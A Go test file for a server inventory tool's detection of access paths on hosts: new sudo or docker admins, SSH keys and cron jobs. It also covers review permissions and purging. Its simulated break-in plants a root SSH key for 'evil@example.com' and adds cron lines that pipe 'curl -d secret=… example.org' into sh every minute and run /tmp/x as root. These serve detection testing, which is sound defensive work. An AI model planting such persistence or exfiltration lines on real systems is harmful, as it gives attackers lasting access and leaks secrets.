package server_test

import (
	"cmp"
	"fmt"
	"slices"
	"strings"
	"testing"

	"github.com/mtsonline/serverinventory/internal/doors"
	"github.com/mtsonline/serverinventory/internal/inventory"
	"github.com/mtsonline/serverinventory/internal/sshtest"
)

func (c *client) doors(q string) []doors.Door {
	c.e.t.Helper()
	var d doors.Page
	c.must("GET", "/doors"+q, nil, &d, 200)
	if d.Total != len(d.Doors) {
		c.e.t.Fatalf("%d of %d", len(d.Doors), d.Total)
	}
	return d.Doors
}

// told: the entries in short, by their name.
func told(list []doors.Door) string {
	out := []string{}
	for _, d := range list {
		out = append(out, d.Label()+":"+d.State+":"+d.Origin)
	}
	slices.SortFunc(out, cmp.Compare)
	return strings.Join(out, " ")
}

// TestDoors: from the server to the list, the warning, a look at it, and its
// end. What was there at first is known; what comes later is not.
func TestDoors(t *testing.T) {
	f := newField(t)
	e, a := f.e, f.a
	f.start()
	cred := f.credential("k", "inventar", "sudo", nil)
	f.everywhere(cred.ID)
	id, h := f.played("web", "10.1.0.1")
	d := &sshtest.Doors{Sudo: []string{"anna"}, Keys: map[string]string{"/home/anna/.ssh/authorized_keys": sshtest.Key("a", "anna@example.com")},
		Cron: map[string]string{"/etc/cron.d/logs": "0 3 * * * root /usr/sbin/logrotate\n"}, Plain: true}
	h.Lock()
	h.Keys["inventar"], h.More = []string{cred.PublicKey}, func(l string) (sshtest.Answer, bool) { return d.Answer(l, h.AsRoot) }
	h.Unlock()
	f.state(id, "key_new")
	f.trust(id)
	f.settled(id)
	step := func(name, q, want string, change func()) {
		t.Helper()
		if change != nil {
			h.Lock()
			change()
			h.Unlock()
			f.check(id)
			f.settled(id)
		}
		if got := told(a.doors(q)); got != want {
			t.Fatalf("%s:\n got %s\nwant %s", name, got, want)
		}
	}
	warned := func(want string) {
		t.Helper()
		e.judge()
		got := []string{}
		for _, r := range []string{"admins", "keys", "jobs"} {
			if w := a.warnings("?rule=" + r); w != "" {
				got = append(got, w)
			}
		}
		if s := strings.Join(got, " | "); s != want {
			t.Fatalf("warnings: %s, want %s", s, want)
		}
	}
	server := fmt.Sprintf("/hosts/%d", id)
	var x doors.OfHost
	step("first look, without root", "", "/usr/sbin/logrotate:known:first anna:known:first root:known:first", nil)
	if a.must("GET", server+"/doors", nil, &x, 200); len(x.Reads) != 2 || x.Reads[0].Kind != "admin" || x.Reads[0].Whole || x.Reads[0].Total != 2 || !x.Reads[1].Whole || len(x.Open) != 0 || !x.Accept {
		t.Fatalf("%+v", x)
	}
	step("root may read all for the first time: that is no news", "", "/usr/sbin/logrotate:known:first anna:known:first anna@example.com:known:first root:known:first", func() { d.Plain = false })
	warned("")
	step("nothing has changed", "?state=open", "", func() {})

	// somebody breaks in
	step("a key, an administrator, a job", "?state=open", "/usr/bin/curl -d … | sh:open:new bert:open:new evil@example.com:open:new", func() {
		d.Docker = []string{"bert"}
		d.Keys["/root/.ssh/authorized_keys"] = sshtest.Key("b", "evil@example.com")
		d.Cron["/etc/cron.d/update"] = "* * * * * root /usr/bin/curl -d secret=1234 example.org | sh\n"
	})
	warned("web admins 2 | web keys 2 | web jobs 1")
	if n := e.count(`SELECT (SELECT count(*) FROM host_doors d WHERE d::text LIKE '%1234%') + (SELECT count(*) FROM host_results r WHERE r.module='access' AND (r::text LIKE '%1234%' OR r::text LIKE '%SHA256:%'))`); n != 0 {
		t.Fatal("the command is kept with its secret, or the keys are kept twice")
	}
	step("where a key is valid", "?q=SHA256:"+strings.Repeat("B", 43), "evil@example.com:open:new", nil)
	for q, want := range map[string]int{"?kind=key": 2, "?account=root": 4, "?kind=admin&state=known": 2, "?state=gone": 0, "?q=web+cron": 2, fmt.Sprintf("?host=%d", id): 7, "?host=999": 0} {
		if n := len(a.doors(q)); n != want {
			t.Errorf("%s: %d, want %d", q, n, want)
		}
	}
	for _, q := range []string{"?kind=x", "?state=x", "?sort=x", "?limit=7", "?host=x", "?q=" + strings.Repeat("x", 201)} {
		a.must("GET", "/doors"+q, nil, nil, 400)
	}

	// rights
	open := a.doors("?state=open")
	top, ids := int64(0), []int64{}
	for _, o := range open {
		top, ids = max(top, o.Seq), append(ids, o.ID)
	}
	look := func(as string, seq int64, ids ...int64) map[string]any {
		return map[string]any{"ids": ids, "seq": seq, "as": as, "note": "von Anna"}
	}
	nobody := e.client()
	nobody.must("GET", "/doors", nil, nil, 401)
	nobody.login("nobody@example.com")
	for _, p := range []string{"/doors", "/doors/counts?by=kind", "/doors/export.csv", server + "/doors"} {
		nobody.must("GET", p, nil, nil, 403)
	}
	vera := e.member(a, "vera@example.com", server, inventory.PermView, doors.PermView)
	if l := vera.doors(""); len(l) != 7 || l[0].Accept {
		t.Fatalf("%+v", l)
	}
	vera.must("POST", "/doors/look", look("fine", top, ids...), nil, 403)
	other := a.add("/hosts", host("db", "10.2.0.1"))
	olga := e.member(a, "olga@example.com", fmt.Sprintf("/hosts/%d", other), inventory.PermView, doors.PermView, doors.PermAccept)
	if l := olga.doors(""); len(l) != 0 {
		t.Fatalf("%+v", l)
	}
	e.allHosts(a, "olga@example.com") // sees the server, but not who gets into it
	olga.must("GET", server, nil, nil, 200)
	if l := olga.doors(""); len(l) != 0 {
		t.Fatalf("%+v", l)
	}
	olga.must("GET", server+"/doors", nil, nil, 404)
	olga.must("POST", "/doors/look", look("fine", top, ids...), nil, 404)

	// looking at them: only what the person has seen
	a.must("POST", "/doors/look", look("fine", top-1, ids...), nil, 409)
	a.must("POST", "/doors/look", look("else", top, ids...), nil, 400)
	a.must("POST", "/doors/look", look("fine", top), nil, 400)
	a.must("POST", "/doors/look", look("fine", top, append([]int64{99999}, ids...)...), nil, 404)
	if n := e.count(`SELECT count(*)::int FROM host_doors WHERE accepted_by IS NOT NULL`); n != 0 {
		t.Fatal("a part was accepted")
	}
	a.must("POST", "/doors/look", look("fine", top, ids...), nil, 200)
	a.must("POST", "/doors/look", look("fine", top, ids...), nil, 409)
	warned("")
	if n := e.count(`SELECT count(*)::int FROM audit_log WHERE action='door.fine' AND entity='host' AND entity_id=$1`, id); n != 1 {
		t.Fatalf("%d entries in the log", n)
	}
	step("accepted stays accepted", "?state=open", "", func() {})

	// more rights than before are news; fewer are not, and neither are the usual groups in place of the rules
	step("bert may also use sudo", "?state=open", "bert:open:new", func() { d.Sudo = []string{"anna", "bert"} })
	a.must("POST", "/doors/look", look("fine", a.doors("?state=open")[0].Seq, a.doors("?state=open")[0].ID), nil, 200)
	step("fewer rights", "?state=open", "", func() { d.Docker = nil })
	step("without root: what is not read is not gone, and nothing is new", "?state=open", "", func() { d.Plain = true })
	step("nothing is gone", "?state=gone", "", nil)
	step("a part of the keys is not all of them", "?state=gone", "", func() { d.Homes = true })
	if a.must("GET", server+"/doors", nil, &x, 200); len(x.Reads) != 3 || x.Reads[1].Kind != "key" || x.Reads[1].Whole || x.Reads[1].Total != 2 {
		t.Fatalf("%+v", x.Reads)
	}
	step("but a new right is", "?state=open", "anna:open:new", func() { d.Docker = []string{"anna"} })
	a.must("POST", "/doors/look", look("removed", a.doors("?state=open")[0].Seq, a.doors("?state=open")[0].ID), nil, 200)
	step("said to be removed, but still there", "?state=open", "anna:open:new", func() {})
	a.must("POST", "/doors/look", look("fine", a.doors("?state=open")[0].Seq, a.doors("?state=open")[0].ID), nil, 200)

	// gone, and back again
	key := d.Keys["/root/.ssh/authorized_keys"]
	step("a key is gone", "?state=gone", "evil@example.com:gone:new", func() { d.Plain = false; delete(d.Keys, "/root/.ssh/authorized_keys") })
	step("and back", "?state=open", "evil@example.com:open:new", func() { d.Keys["/root/.ssh/authorized_keys"] = key })
	if o := a.doors("?state=open")[0]; o.Note != "" || o.By != "" {
		t.Fatalf("%+v", o)
	}
	step("keys of this app are no news, wherever they are; another name for a key is none", "?state=open", "evil@example.com:open:new", func() {
		d.Keys["/home/bert/.ssh/authorized_keys"] = "256 " + cred.Fingerprint + " inventar (ED25519)\n"
		d.Keys["/home/anna/.ssh/authorized_keys"] = sshtest.Key("a", "anna@home.example.com")
	})
	step("the key of the app", "?q=inventar", "inventar:known:own", nil)

	// jobs that come with a package, and one put into its file
	step("a package", "?q=mdadm", "/usr/share/mdadm/checkarray:known:package", func() {
		d.Cron["/etc/cron.d/mdadm"], d.Owned = "57 0 * * 0 root /usr/share/mdadm/checkarray\n", map[string]string{"/etc/cron.d/mdadm": "mdadm"}
	})
	step("a line in the file of a package", "?q=mdadm&state=open", "/tmp/x:open:new", func() { d.Cron["/etc/cron.d/mdadm"] += "* * * * * root /tmp/x\n" })
	step("only what is hidden has changed", "?q=curl", "/usr/bin/curl -d … | sh:open:new", func() {
		d.Cron["/etc/cron.d/update"] = "* * * * * root /usr/bin/curl -d secret=5678 example.org | sh\n"
	})

	// open again
	known := a.doors("?kind=admin&account=root")[0]
	a.must("POST", "/doors/look", look("open", known.Seq, known.ID), nil, 200)
	step("open again", "?kind=admin&state=open", "root:open:new", nil)
	a.must("POST", "/doors/look", look("open", known.Seq+1000, known.ID), nil, 409)

	// what is long gone is deleted
	e.exec(`UPDATE host_doors SET gone_at=now() - interval '360 days' WHERE gone_at IS NOT NULL`)
	svc := &doors.Service{Pool: e.pool}
	if err := svc.Purge(t.Context()); err != nil {
		t.Fatal(err)
	}
	if n := e.count(`SELECT count(*)::int FROM host_doors WHERE gone_at IS NOT NULL`); n != 1 {
		t.Fatalf("%d left", n)
	}
	e.exec(`UPDATE host_doors SET gone_at=now() - interval '370 days' WHERE gone_at IS NOT NULL`)
	if err := svc.Purge(t.Context()); err != nil {
		t.Fatal(err)
	}
	if n, m := e.count(`SELECT count(*)::int FROM host_doors WHERE gone_at IS NOT NULL`), e.count(`SELECT count(*)::int FROM host_doors`); n != 0 || m < 6 {
		t.Fatalf("%d gone, %d in all", n, m)
	}
}
